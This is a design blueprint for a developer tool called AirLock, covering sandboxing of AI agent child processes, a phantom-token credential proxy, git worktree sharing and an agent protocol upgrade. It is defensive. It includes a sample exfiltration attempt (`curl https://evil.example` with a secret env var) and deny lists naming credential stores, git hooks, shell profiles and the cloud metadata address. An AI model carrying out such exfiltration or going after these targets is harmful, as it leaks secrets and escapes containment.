# Blueprint 22 — Wave 4: Kernel OS Sandbox, Phantom Credentials, Worktree 2.0 & ACP v2

- **Target Workspace:** `@tauri-mcp-hub` (`D:\tauri-mcp-hub`)
- **Live Codebase Baseline:** `v0.4.0` (`src-tauri/src/jobs.rs`, `src-tauri/src/acp_server.rs`, `src-tauri/src/mcp_server/http.rs`, `src-tauri/src/hooks.rs`)
- **Wave 4 Series Scope (After Wave 3 BP-18/19/20 & BP-21):**
  - **BP-21 (Locked):** Code Intelligence & Token Efficiency 2.0 (`rtk-oss`, `ast-grep-core`, `probe` patterns, `code2prompt-core`)
  - **BP-22 (This File):** Kernel OS Sandbox (`microsoft/mxc` + `nono` / `srt-win` fallback), Phantom Credentials (`nono-proxy` pattern), Parallel Worktree 2.0 (`worktrunk` patterns), and ACP v2 Conductor (`agentclientprotocol/rust-sdk`)
- **Governing Skills:** `airlock-blueprint-workflow`, `lean-build`, `mcp-builder`, `tdd-red-green`, `verify-and-stop`
- **Status:** Locked Architecture (Wave 4 — Scheduled After BP-21)

## 1. Executive Summary & Lean Design Goals

AirLock already protects workspaces with path jailing, Command Guard, Sensitive File Guard, SHA-256 snapshots, Git Worktree isolation, and `acp_server.rs`. Blueprint 22 upgrades those four runtime primitives to **kernel-enforced, zero-trust 2026 SOTA** while keeping AirLock 100% Docker-free, portable, and Windows-first:

1. **Kernel OS Containment (`src-tauri/src/os_sandbox.rs`)** *(using [microsoft/mxc](https://github.com/microsoft/mxc) `mxc-sdk` on Windows 11 + [nolabs-ai/nono](https://github.com/nolabs-ai/nono) on macOS/Linux + [anthropics/sandbox-runtime](https://github.com/anthropics/sandbox-runtime) SSRF/WFP fallback patterns)*: Wraps `run_command` / `jobs.rs` child processes in OS-level filesystem & network containment without requiring Docker.
2. **Phantom-Token Credential Proxy (`src-tauri/src/phantom_proxy.rs`)** *(adapted from `nono-proxy` in [nolabs-ai/nono](https://github.com/nolabs-ai/nono))*: Injects sentinel/phantom tokens into child process environments and replaces them with real secrets from `secrets.dpapi` **only** inside AirLock's local Axum egress proxy for explicitly allowlisted hosts + L7 HTTP method/path rules.
3. **Parallel Worktree 2.0 (`src-tauri/src/worktree.rs`)** *(adapted from [max-sixty/worktrunk](https://github.com/max-sixty/worktrunk))*: Eliminates multi-agent worktree friction with `.worktreeinclude` gitignored file sync, copy-on-write build cache sharing (`target/`, `node_modules/`), deterministic `hash_port` allocation, and lifecycle hooks (`post-start`, `pre-merge`, `post-merge`).
4. **ACP v2 Conductor & MCP-over-ACP (`src-tauri/src/acp_server.rs`)** *(using [agentclientprotocol/rust-sdk](https://github.com/agentclientprotocol/rust-sdk))*: Upgrades AirLock's standalone `acp_server.rs` to a composable ACP v1/v2 Conductor with session fork/resume, native MCP-over-ACP injection (with automatic HTTP polyfill fallback), and trace visualization in the Tauri WebView.

### Explicit Non-Goals (Lean Guardrails)
- **No Docker / WSL mandatory requirement for basic sandboxing.** Windows 11 uses native `mxc-sdk` (`processcontainer`); older Windows falls back gracefully to path-jailing + write-restricted tokens with explicit UI status.
- **Zero Microsoft Telemetry in `mxc-sdk`:** Build `mxc-sdk` strictly from source with `MXC_TELEMETRY_COMPONENT_PATH=""`.
- **No A2A federation yet (`a2aproject/a2a-rs` deferred):** Focus on ACP v2 editor/agent parity first; A2A can be added later on the same Axum router if cross-machine peer agents are needed.

## 2. Pillar 1 — Kernel OS Sandbox (`src-tauri/src/os_sandbox.rs`)

### 2.1 Cross-Platform Backend Matrix
| Platform | Primary Backend | Fallback | Enforced Boundaries |
| :--- | :--- | :--- | :--- |
| **Windows 11 (x64/ARM64)** | `mxc-sdk` (`processcontainer`, zero telemetry build) | Path Jail + Write-Restricted Token (`srt-win` pattern) | Read-only/read-write/deny FS paths, loopback egress proxy, UI/clipboard isolation |
| **macOS / Linux** | `nono` crate (Seatbelt / Landlock) | Existing Path Jail + Command Guard | Kernel capability-based FS & network isolation |

### 2.2 Mandatory Escape-Target Protections (Adapted from `sandbox-runtime`)
Regardless of backend, sandboxed child processes always receive mandatory write-deny rules on escape targets:
- `.git/hooks/*`, `.mcp.json`, `mcp.json`, `~/.smart-tauri-hub/secrets.dpapi`, shell profiles (`.bashrc`, `.zshrc`, PowerShell `$PROFILE`).
- **Resolved-Address SSRF Check:** Egress proxy resolves DNS first and blocks private/loopback/link-local/cloud-metadata IPs (`169.254.169.254`, `127.0.0.0/8`, RFC1918) unless explicitly allowlisted.

## 3. Pillar 2 — Phantom-Token Credential Proxy (`src-tauri/src/phantom_proxy.rs`)

- Child processes (and untrusted downstream MCP servers / shell commands) **never receive real API keys** from `secrets.dpapi`.
- Instead, AirLock spawns an ephemeral loopback HTTP proxy bound to `127.0.0.1:<random_port>` and passes `AIRLOCK_PHANTOM_<KEY>=phantom_<hmac>` into the child environment.
- When an outbound request matches an allowlisted `(host, method, path_prefix)` rule (e.g., `api.github.com` `GET /repos/*`), Axum swaps the phantom token for the real secret in transit and strips it before logging.
- If a compromised tool or prompt injection tries to `curl https://evil.example` with the env var, only the useless phantom string leaves the process (and the unallowlisted host is blocked + logged).

## 4. Pillar 3 — Parallel Multi-Agent Worktree 2.0 (`worktrunk` Patterns)

Upgrade AirLock's existing automatic Git Worktree isolation with four high-leverage primitives:
1. **`.worktreeinclude` Sync:** Automatically copy/link explicitly listed gitignored files (e.g., `.env.local`, `src-tauri/.cargo/config.toml`) when spawning a new agent worktree.
2. **Build Cache Sharing:** Share or reflink/junction `target/` and `node_modules/` where safe (Windows NTFS junction / `CARGO_TARGET_DIR` override) so parallel Rust/Node agents avoid cold multi-minute rebuilds.
3. **Deterministic `hash_port` Allocation:** Assign each worktree slug a collision-free local dev port (`BASE + hash(slug) % 1000`) exposed via `AIRLOCK_WORKTREE_PORT`.
4. **Lifecycle Hooks & Clean Merge:** Support workspace-defined `post-start`, `pre-merge`, and `post-merge` hooks (gated by AirLock's guardrail policy) plus a 1-click squash/rebase-merge-cleanup flow in `Diff & Audit`.

## 5. Pillar 4 — ACP v2 Conductor & Native MCP-over-ACP

- Replace custom boilerplate in `src-tauri/src/acp_server.rs` with official **`agent-client-protocol` + `agent-client-protocol-conductor`** crates (`agentclientprotocol/rust-sdk`, Apache-2.0):
  1. **Native MCP-over-ACP + Polyfill:** Automatically inject AirLock's workspace MCP servers into ACP v1/v2 sessions (`agent-client-protocol-rmcp` + `agent-client-protocol-polyfill` HTTP fallback).
  2. **Session Fork & Resume:** Expose ACP v2 `ForkSessionBuilder` / `ResumeSessionBuilder` aligned with `checkpoints.rs`.
  3. **In-App Conductor Trace Viewer:** Render ACP conductor sequence diagrams inside AirLock's `Live Monitor` view alongside BP-18 SQL `trace_spans`.

## 6. Phased Implementation Plan (Wave 4 — Part 2)

1. **Phase 1 — Worktree 2.0 (`worktrunk` Patterns):** `.worktreeinclude`, `CARGO_TARGET_DIR` / cache sharing, `hash_port`, and lifecycle hooks (lowest risk, immediate multi-agent speedup).
2. **Phase 2 — Phantom-Token Proxy (`phantom_proxy.rs`):** Loopback sentinel replacement + resolved-address SSRF guard + unit tests.
3. **Phase 3 — Kernel OS Sandbox (`os_sandbox.rs`):** Integrate zero-telemetry `mxc-sdk` on Windows 11 + `nono` on macOS/Linux behind an opt-in workspace toggle (`sandbox_mode: off | standard | kernel`).
4. **Phase 4 — ACP v2 Conductor (`acp_server.rs`):** Migrate to `agentclientprotocol/rust-sdk` with MCP-over-ACP + trace viewer integration.
